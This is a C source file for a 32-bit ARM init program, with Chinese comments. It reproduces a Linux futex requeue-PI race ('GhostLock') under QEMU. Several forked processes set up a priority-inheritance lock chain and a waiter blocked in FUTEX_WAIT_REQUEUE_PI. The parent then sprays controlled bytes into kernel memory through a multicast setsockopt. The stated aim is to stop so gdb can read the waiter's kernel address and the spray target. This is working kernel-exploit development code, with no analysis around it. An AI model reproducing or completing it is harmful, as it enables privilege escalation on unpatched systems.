/* 32 位 init：在 QEMU 里复现 GhostLock 舞蹈，并停在"W 已阻塞"状态，
 * 供 gdb 读 task->pi_blocked_on ⇒ 得 compat 下 waiter 的绝对地址/深度 */
typedef unsigned char u8; typedef unsigned short u16; typedef unsigned int u32; typedef unsigned long long u64;
static inline long sc6(long n,long a,long b,long c,long d,long e,long f){
    register long r0 __asm__("r0")=a; register long r1 __asm__("r1")=b;
    register long r2 __asm__("r2")=c; register long r3 __asm__("r3")=d;
    register long r4 __asm__("r4")=e; register long r5 __asm__("r5")=f;
    register long r7 __asm__("r7")=n;
    __asm__ volatile("svc #0":"+r"(r0):"r"(r1),"r"(r2),"r"(r3),"r"(r4),"r"(r5),"r"(r7):"memory");
    return r0; }
static long sc(long n,long a,long b,long c){ return sc6(n,a,b,c,0,0,0); }
void *memset(void*d,int c,unsigned n){ unsigned char*p=(unsigned char*)d; while(n--)*p++=(unsigned char)c; return d; }
static void put(const char*s,int n){ sc(4,1,(long)s,n); }
#define SYS_exit 1
#define SYS_fork 2
#define SYS_getpid 20
#define SYS_nanosleep 162
#define SYS_mmap2 192
#define SYS_futex 240
#define SYS_mount 21
#define SYS_socket 281
#define SYS_setsockopt 294
#define FUTEX_LOCK_PI 6
#define FUTEX_WAIT_REQUEUE_PI 11
#define FUTEX_CMP_REQUEUE_PI 12
static void ms(unsigned m){ unsigned int ts[2]; ts[0]=m/1000; ts[1]=(m%1000)*1000000u; sc(SYS_nanosleep,(long)ts,0,0); }
void _start(void)
{
    long p = sc6(SYS_mmap2,0,4096,3,0x21,-1,0);
    if (p<0 && p>-4096) { put("mmapfail\n",9); for(;;){} }
    u32 *L=(u32*)p, *M1=(u32*)(p+64), *M2=(u32*)(p+128), *L2=(u32*)(p+192), *L3=(u32*)(p+320);
    volatile u32 *rdy=(volatile u32*)(p+256);
    *L=*M1=*M2=*L2=*L3=0; *rdy=0;
    put("PI32 init\n",10);
    long w = sc(SYS_fork,0,0,0);
    if (w==0) {
        sc6(SYS_futex,(long)M2,FUTEX_LOCK_PI,0,0,0,0); *rdy|=1;
        sc6(SYS_futex,(long)L2,FUTEX_WAIT_REQUEUE_PI,0,0,(long)L,0);
        put("W back\n",7);
        for(;;) ms(1000);            /* 停在用户态，等 gdb */
    }
    long t2 = sc(SYS_fork,0,0,0);
    if (t2==0) {
        sc6(SYS_futex,(long)M1,FUTEX_LOCK_PI,0,0,0,0); *rdy|=2;
        while ((*rdy & 1)==0) ms(10);
        sc6(SYS_futex,(long)M2,FUTEX_LOCK_PI,0,0,0,0);
        for(;;) ms(1000);
    }
    long t1 = sc(SYS_fork,0,0,0);
    if (t1==0) {
        sc6(SYS_futex,(long)L,FUTEX_LOCK_PI,0,0,0,0); *rdy|=4;
        while ((*rdy & 2)==0) ms(10);
        sc6(SYS_futex,(long)M1,FUTEX_LOCK_PI,0,0,0,0);
        for(;;) ms(1000);
    }
    { int i; for (i=0;i<200 && (*rdy&7)!=7;i++) ms(20); }
    ms(500);
    put("RQ1 now\n",8);
    { long r = sc6(SYS_futex,(long)L2,FUTEX_CMP_REQUEUE_PI,1,1,(long)L,0);
      { char m[12]; int n=0; long e=r; m[n++]='r';m[n++]='1';m[n++]='='; if(e<0){m[n++]='-';e=-e;} m[n++]=(char)('0'+(e/10)%10); m[n++]=(char)('0'+e%10); m[n++]='\n'; put(m,n);} }
    put("RQ1 done (W 阻塞中，等 gdb 读 pbo)\n",34);
    {   /* 父（32 位）做一次 MCAST 喷涂，供 gdb 在 copy_from_user 处读 gsr 目标地址 */
        unsigned char buf[264]; int i; long sk, rr;
        for (i=0;i<264;i++) buf[i]=0;
        for (i=0;i+8<=264;i+=8) *(u64*)(buf+i)=0xAA00000000000000ULL|(u64)i;
        *(u32*)buf=0; *(u16*)(buf+4)=2; *(u32*)(buf+8)=0x0100FFEF;
        *(u16*)(buf+0x84)=2; *(u32*)(buf+0x88)=0x0100007f;
        sk = sc(SYS_socket,2,2,0);
        { u32 mr[2]; mr[0]=0x0100FFEF; mr[1]=0; sc6(SYS_setsockopt,sk,0,35,(long)mr,8,0); }
        put("STAMP now\n",10);
        rr = sc6(SYS_setsockopt,sk,0,43,(long)buf,264,0);
        put("STAMP done\n",11);
        if (rr) { put("sofail\n",7); }
    }
    for (;;) ms(1000);            /* 停住不动，等 gdb */
}
